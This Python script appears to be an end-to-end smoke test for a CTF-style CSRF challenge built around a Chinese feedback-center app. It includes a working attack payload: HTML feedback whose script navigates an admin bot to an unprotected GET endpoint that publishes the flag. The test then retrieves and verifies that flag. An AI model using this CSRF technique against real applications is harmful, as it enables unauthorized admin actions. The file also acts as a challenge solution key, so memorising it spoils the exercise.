#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CSRF 场景端到端冒烟测试（仅 Python 标准库）。

测试需要从新启动的实例开始（publicFlag 初始为 false）。正常 HTML 反馈只会被
管理员机器人查看；攻击 HTML 会让机器人在跨端口预览页中自动向管理员状态接口
发起 GET，浏览器自动携带 HttpOnly JSESSIONID；随后 /api/public/flag 才公开。
"""

from __future__ import annotations

import argparse
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def request(method: str, url: str, payload: dict | None = None, timeout: float = 10.0):
    data = None
    headers = {"Accept": "application/json, text/html;q=0.9, */*;q=0.1"}
    if payload is not None:
        data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            body = response.read().decode("utf-8", errors="replace")
            return response.status, {k.lower(): v for k, v in response.headers.items()}, body
    except urllib.error.HTTPError as error:
        body = error.read().decode("utf-8", errors="replace")
        return error.code, {k.lower(): v for k, v in error.headers.items()} if error.headers else {}, body
    except Exception as error:  # noqa: BLE001
        return 0, {}, str(error)


def as_json(body: str):
    try:
        return json.loads(body)
    except Exception:  # noqa: BLE001
        return {}


def poll_submission(base: str, submission_id: str, timeout: float = 35.0) -> dict:
    deadline = time.monotonic() + timeout
    latest = {}
    while time.monotonic() < deadline:
        status, _, body = request("GET", f"{base}/api/submissions/{submission_id}")
        if status == 200:
            latest = as_json(body)
            if latest.get("status") in {"viewed", "completed", "failed"}:
                return latest
        time.sleep(0.35)
    return latest


def main() -> int:
    parser = argparse.ArgumentParser(description="CSRF scenario smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:18008")
    parser.add_argument("--expected-flag", default="")
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    c = Checker()

    print(
        f"=== csrf-java-spring smoke test | base={base} | "
        f"expected={'<provided>' if args.expected_flag else '<not provided>'} ==="
    )

    # 1-3. 健康检查、首页与样式
    status, _, body = request("GET", f"{base}/healthz")
    health = as_json(body)
    c.check(
        "healthz returns 200 UP",
        status == 200 and health.get("status") == "UP",
        f"HTTP {status} {body.strip()[:100]}",
    )
    flag_hint = args.expected_flag.strip()
    c.check(
        "healthz does not leak the flag",
        not flag_hint or flag_hint not in body,
        "expected flag not present" if flag_hint else "no expected flag supplied",
    )
    status, _, home = request("GET", f"{base}/")
    c.check(
        "home renders the Chinese NoticeHub feedback center",
        status == 200 and "NoticeHub" in home and "反馈中心" in home and 'id="feedbackForm"' in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    lowered_home = home.lower()
    c.check(
        "home hides challenge hints and internal implementation words",
        all(word not in lowered_home for word in ("csrf", "18081", "/api/public/flag", "127.0.0.1:8080", "flag{")),
        "business UI only",
    )
    status, headers, css = request("GET", f"{base}/style.css")
    c.check(
        "stylesheet loads with CSS content type",
        status == 200 and "text/css" in headers.get("content-type", "").lower() and ":root" in css,
        f"HTTP {status} content-type={headers.get('content-type', '')} bytes={len(css.encode('utf-8'))}",
    )
    status, headers, js = request("GET", f"{base}/app.js")
    c.check(
        "front-end script loads and uses textContent for dynamic values",
        status == 200
        and "javascript" in headers.get("content-type", "").lower()
        and "textContent" in js
        and "/api/public/flag" in js,
        f"HTTP {status} bytes={len(js.encode('utf-8'))}",
    )

    # 4-7. 初始状态：公告未公开，管理员入口不可从宿主访问
    status, _, body = request("GET", f"{base}/api/public/flag")
    c.check(
        "public flag is not available before the administrator state change",
        status == 404 and not (flag_hint and flag_hint in body),
        f"HTTP {status} {body.strip()[:100]}",
    )
    status, _, body = request("GET", f"{base}/admin/login")
    c.check(
        "admin login page is forbidden from outside the container loopback",
        status == 403 and "管理口令" not in body,
        f"HTTP {status}",
    )
    status, _, body = request("POST", f"{base}/admin/login", {"password": "guessed"})
    c.check(
        "the random admin password cannot be bypassed from the published port",
        status in {403, 401, 415} and "flag{" not in body,
        f"HTTP {status}",
    )
    status, _, body = request("GET", f"{base}/api/admin/settings/publish")
    c.check(
        "state-changing admin endpoint requires an authenticated admin session",
        status == 401 and "需要管理员会话" in body,
        f"HTTP {status} {body.strip()[:120]}",
    )

    # 8-9. 正常 HTML 反馈被管理员机器人查看，但不会公开 Flag
    safe_title = "希望增加导出功能-" + uuid.uuid4().hex[:6]
    safe_html = "<p>希望增加报表导出功能，方便整理材料。</p>"
    status, _, body = request(
        "POST", f"{base}/api/submissions", {"title": safe_title, "content": safe_html}
    )
    safe = as_json(body)
    c.check(
        "a normal HTML feedback is accepted",
        status == 202 and safe.get("id") and safe.get("status") == "pending",
        f"HTTP {status} id={str(safe.get('id', ''))[:8]}",
    )
    safe_done = poll_submission(base, str(safe.get("id", "")))
    c.check(
        "the admin browser reviews the normal feedback without publishing the flag",
        safe_done.get("status") == "viewed",
        f"status={safe_done.get('status')}",
    )
    c.check(
        "normal feedback response contains no flag",
        not flag_hint or flag_hint not in json.dumps(safe_done, ensure_ascii=False),
        "checked status view",
    )
    status, _, _ = request("GET", f"{base}/api/public/flag")
    c.check(
        "flag remains private after the normal feedback",
        status == 404,
        f"HTTP {status}",
    )

    # 10. 构造攻击 HTML：跨端口预览页执行 JS，顶层导航到主应用的脆弱 GET 接口。
    attack_html = (
        '<!doctype html><html><head><meta charset="utf-8"><title>反馈预览</title></head>'
        '<body><p>图片加载中……</p><script>'
        "window.location = 'http://127.0.0.1:8080/api/admin/settings/publish';"
        "</script></body></html>"
    )
    attack_title = "页面图片预览问题-" + uuid.uuid4().hex[:6]
    status, _, body = request(
        "POST", f"{base}/api/submissions", {"title": attack_title, "content": attack_html}
    )
    attack = as_json(body)
    c.check(
        "the malicious HTML feedback is accepted",
        status == 202 and attack.get("id") and attack.get("status") == "pending",
        f"HTTP {status} id={str(attack.get('id', ''))[:8]}",
    )
    completed = poll_submission(base, str(attack.get("id", "")))
    delivery = completed.get("delivery") or {}
    c.check(
        "the admin browser automatically completes the CSRF state change",
        completed.get("status") == "completed" and delivery.get("changed") is True,
        f"status={completed.get('status')} changed={delivery.get('changed')}",
    )
    c.check(
        "delivery is attributed to the real HtmlUnit browser engine",
        "HtmlUnit" in str(delivery.get("browserEngine", "")),
        f"engine={delivery.get('browserEngine')}",
    )
    c.check(
        "delivery is a cross-port preview request with a Referer from 127.0.0.1:18081",
        str(delivery.get("targetPath", "")).startswith("/api/admin/settings/")
        and str(delivery.get("referer", "")).startswith("http://127.0.0.1:18081/preview/"),
        f"target={delivery.get('targetPath')} referer={str(delivery.get('referer', ''))[:48]}",
    )
    c.check(
        "the browser automatically carried the administrator session cookie",
        delivery.get("sessionCookieCarried") is True and delivery.get("adminSessionVerified") is True,
        "sessionCookieCarried=True adminSessionVerified=True",
    )
    c.check(
        "the state change used the unprotected GET endpoint",
        delivery.get("httpMethod") == "GET" and delivery.get("publicFlag") is True,
        f"method={delivery.get('httpMethod')} publicFlag={delivery.get('publicFlag')}",
    )
    c.check(
        "the status response is now public without revealing cookies or passwords",
        completed.get("status") == "completed"
        and "JSESSIONID" not in json.dumps(completed, ensure_ascii=False)
        and "password" not in json.dumps(completed, ensure_ascii=False).lower(),
        "only non-sensitive delivery metadata is present",
    )

    # 11. 状态改变后读取公开 Flag，并验证。
    status, headers, body = request("GET", f"{base}/api/public/flag")
    flag_json = as_json(body)
    published_flag = str(flag_json.get("flag", "")).strip()
    c.check(
        "the public flag is available only after the CSRF state change",
        status == 200 and flag_json.get("published") is True and bool(published_flag),
        f"HTTP {status} published={flag_json.get('published')}",
    )
    c.check(
        "the published flag contains the flag{...} format",
        published_flag.startswith("flag{") and published_flag.endswith("}"),
        f"length={len(published_flag)}",
    )
    if flag_hint:
        c.check(
            "the published flag equals the injected expected flag",
            published_flag == flag_hint,
            f"expected={flag_hint} extracted={published_flag}",
        )

    status, _, body = request("POST", f"{base}/verify", {"flag": "wrong-" + uuid.uuid4().hex})
    c.check(
        "/verify rejects a wrong flag",
        status == 200 and as_json(body) == {"passed": False},
        f"HTTP {status} {body.strip()}",
    )
    status, _, body = request("POST", f"{base}/verify", {})
    c.check(
        "/verify rejects a missing flag",
        status == 200 and as_json(body) == {"passed": False},
        f"HTTP {status} {body.strip()}",
    )
    status, _, body = request("POST", f"{base}/verify", {"flag": ""})
    c.check(
        "/verify rejects an empty flag",
        status == 200 and as_json(body) == {"passed": False},
        f"HTTP {status} {body.strip()}",
    )
    status, _, body = request("POST", f"{base}/verify", {"flag": 12345})
    c.check(
        "/verify rejects a non-string flag",
        status == 200 and as_json(body) == {"passed": False},
        f"HTTP {status} {body.strip()}",
    )
    status, _, body = request("POST", f"{base}/verify", {"flag": published_flag})
    c.check(
        "/verify accepts the flag obtained through the CSRF chain and returns only passed",
        status == 200 and as_json(body) == {"passed": True} and published_flag not in body,
        f"HTTP {status} {body.strip()}",
    )
    c.check(
        "/verify never echoes the expected flag in its response",
        published_flag not in body,
        "correct-flag response checked",
    )

    # 12. 利用后业务仍可用，管理入口仍不对外。
    status, _, home_after = request("GET", f"{base}/")
    c.check(
        "the home page still renders after the exploit",
        status == 200 and "NoticeHub" in home_after,
        f"HTTP {status}",
    )
    status, _, _ = request("GET", f"{base}/admin/login")
    c.check(
        "the admin login remains blocked from the published port after the exploit",
        status == 403,
        f"HTTP {status}",
    )

    print(f"=== RESULT: {c.passed}/{c.passed + c.failed} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
